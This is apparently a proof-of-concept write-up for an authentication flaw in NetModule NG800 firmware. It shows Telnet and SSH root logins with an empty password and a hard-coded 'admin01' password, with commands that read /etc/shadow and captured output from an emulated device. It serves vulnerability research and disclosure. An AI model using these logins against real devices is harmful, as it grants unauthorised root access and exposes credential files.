# PoC — NetModule NG800 (NETBIRD 5.0.0.104): root login with an empty password (B16-22)

Lab use only, on devices you are authorised to test.

## 1. Against a device in factory-default state

```
python3 telnet_blank_login.py <device> [port=23] [user=root]
```
Standard library only (own minimal Telnet client). It connects, types the user name, sends nothing else,
and runs `id -u; id`, `cat /etc/release-info`, `head -n 2 /etc/shadow` in the resulting session.
Captured against the emulated device (`emu/evidence/quick/poc_standalone.txt`, exit status 0):

```
netbird login: <typed 'root'>
root
BusyBox v1.35.0 () built-in shell (ash)
/root $ id -u; id
0
uid=0(admin) gid=0(root) groups=0(root)     <- uid 0 is shared by admin and root
/root cat /etc/release-info                 <- cosmetic: the "/root " prompt fragment is printed glued to the next line
version: 5.0.0.104
```

SSH needs no script at all — dropbear runs with `-B` and accepts the `none` authentication for the blank account:

```
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password root@<device> 'id; cat /etc/release-info'
Authenticated to <device> using "none".
uid=0(admin) gid=0(root) groups=0(root)
```

Related: once the vendor account script `modifyAdminAccount` has run while no admin password is configured,
`root` and `admin` have the hard-coded password `admin01` (Telnet `root` / `admin01` → shell, `emu/evidence/quick/telnet_d2_root_admin01.txt`).

## 2. Reproduce the emulation (Tsinghua server)

Full-system QEMU: the firmware's own rootfs (TLV member `0x1000`, POSIX tar) is packed into an initramfs and
booted with a generic Debian armmp kernel on `qemu-system-arm -M virt`; the vendor `/etc/preinit`, `/sbin/init`,
`rcS` and `init.d` scripts run unmodified. Host loopback ports are forwarded to the guest (23, 22, 80).
The tar is obtained by splitting the image into its big-endian `[tag:u32][len:u32][data]` members and inflating
the gzip member with tag `0x1000` (file offset 3875).

```
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
R=~/FirmwareUpdateAudit/cve_reports/NetModule/NG800__B16-22
mkdir -p $R/_work/emu $R/_work/emu_out
python3 -I $R/poc/emu/emu_login.py  $R/_work/emu $R/_work/emu_out       <rootfs tar> $R/poc/telnet_blank_login.py
python3 -I $R/poc/emu/emu_quick.py  $R/_work/emu $R/_work/emu_out_quick <rootfs tar> $R/poc/telnet_blank_login.py
rm -rf $R/_work; pgrep -a qemu-system | grep NG800__B16-22      # must print nothing
```
`emu_login.py` runs probes A (Telnet root), B (SSH root), P (this PoC), E (Telnet admin), C (serial console)
and D (vendor `modifyAdminAccount` with no admin password set, then login with `admin01`).
`emu_quick.py` runs only P and D, inside the first boot cycle.
`transcript.py` renders the annotated Telnet transcripts (`.txt`) as terminal text.

## 3. Evidence (`emu/evidence/`, captured verbatim, nothing synthesised)

| Path | Content |
|---|---|
| `final/driver.log`, `final/run.json` | main run (2026-12-28 21:35–21:40 CST): results of probes A, B, P, E, C |
| `final/telnet_root_empty_pw.txt` / `.raw` / `.rendered.txt` | Telnet session A: annotated transcript (sent / received bytes), raw server stream, rendered text |
| `final/ssh_root.txt`, `final/ssh_root.verbose.txt` | SSH session B: short view and full `ssh -v` output |
| `final/telnet_admin_empty_pw.*` | Telnet session E (account `admin` → NetModule CLI) |
| `final/serial_root_empty_pw.txt` | serial console session C |
| `final/http_login_page.txt`, `final/console.log` | unauthenticated `GET /admin/login.php`; complete boot console |
| `final/poc_standalone_attempt1_wrong_arg.txt` | first attempt of probe P: **my** launch command passed a wrong path to the driver, the PoC itself did not run |
| `quick/` | second boot (21:49–21:53 CST): P (the PoC, exit 0), D1 (`modifyAdminAccount` → hash of `admin01` in `/etc/shadow`), D2 (login with `admin01`) |
| `quick1/` | previous attempt of the second boot: P OK, D1 OK, D2 failed because the first driver version sent only ENTER instead of the password (fixed before `quick/`) |
| `run1/` | first boot of the session: Telnet A incl. `swupdate -h` output (`-f  force update`), SSH B |

Reading notes:

- `final/driver.log`: `P … "exit": 2` (wrong argument, see above); `C … "uid0": false` — the serial-console login did reach the BusyBox
  shell prompt, but the guest rebooted before `id` was executed; `D1`/`D2 … false` — the first multi-cycle driver took a stale prompt of the
  first boot as the "second boot ready" signal and started them against the rebooting guest (fixed, redone in `emu_quick.py` → `quick/`).
- Driver annotation quirks in `quick/telnet_d*_*.txt`: the notes "no end marker for" and "command returned non-zero" are false alarms of the
  note logic; the `__END_42_<rc>__` markers in the server text are authoritative (all `_0_`, except `ls` of the removed `/etc/factory-state`: `_1_`).
  In D1 the first command piped the wrapper output into `grep`, so no marker was printed at all.
- Two driver fixes were made after the main run and are contained in the archived `emu_login.py`: probe D2 now sends the password bytes,
  and the end-marker wait accepts non-zero exit codes. The `cli_banner` flag of probe E was corrected to the real banner text after the third boot.
- The emulated guest reboots itself about 200 s after boot: without eMMC/overlay the vendor `S280update` script runs its
  "Finishing software update" path. This is an artefact of the environment, not device behaviour.
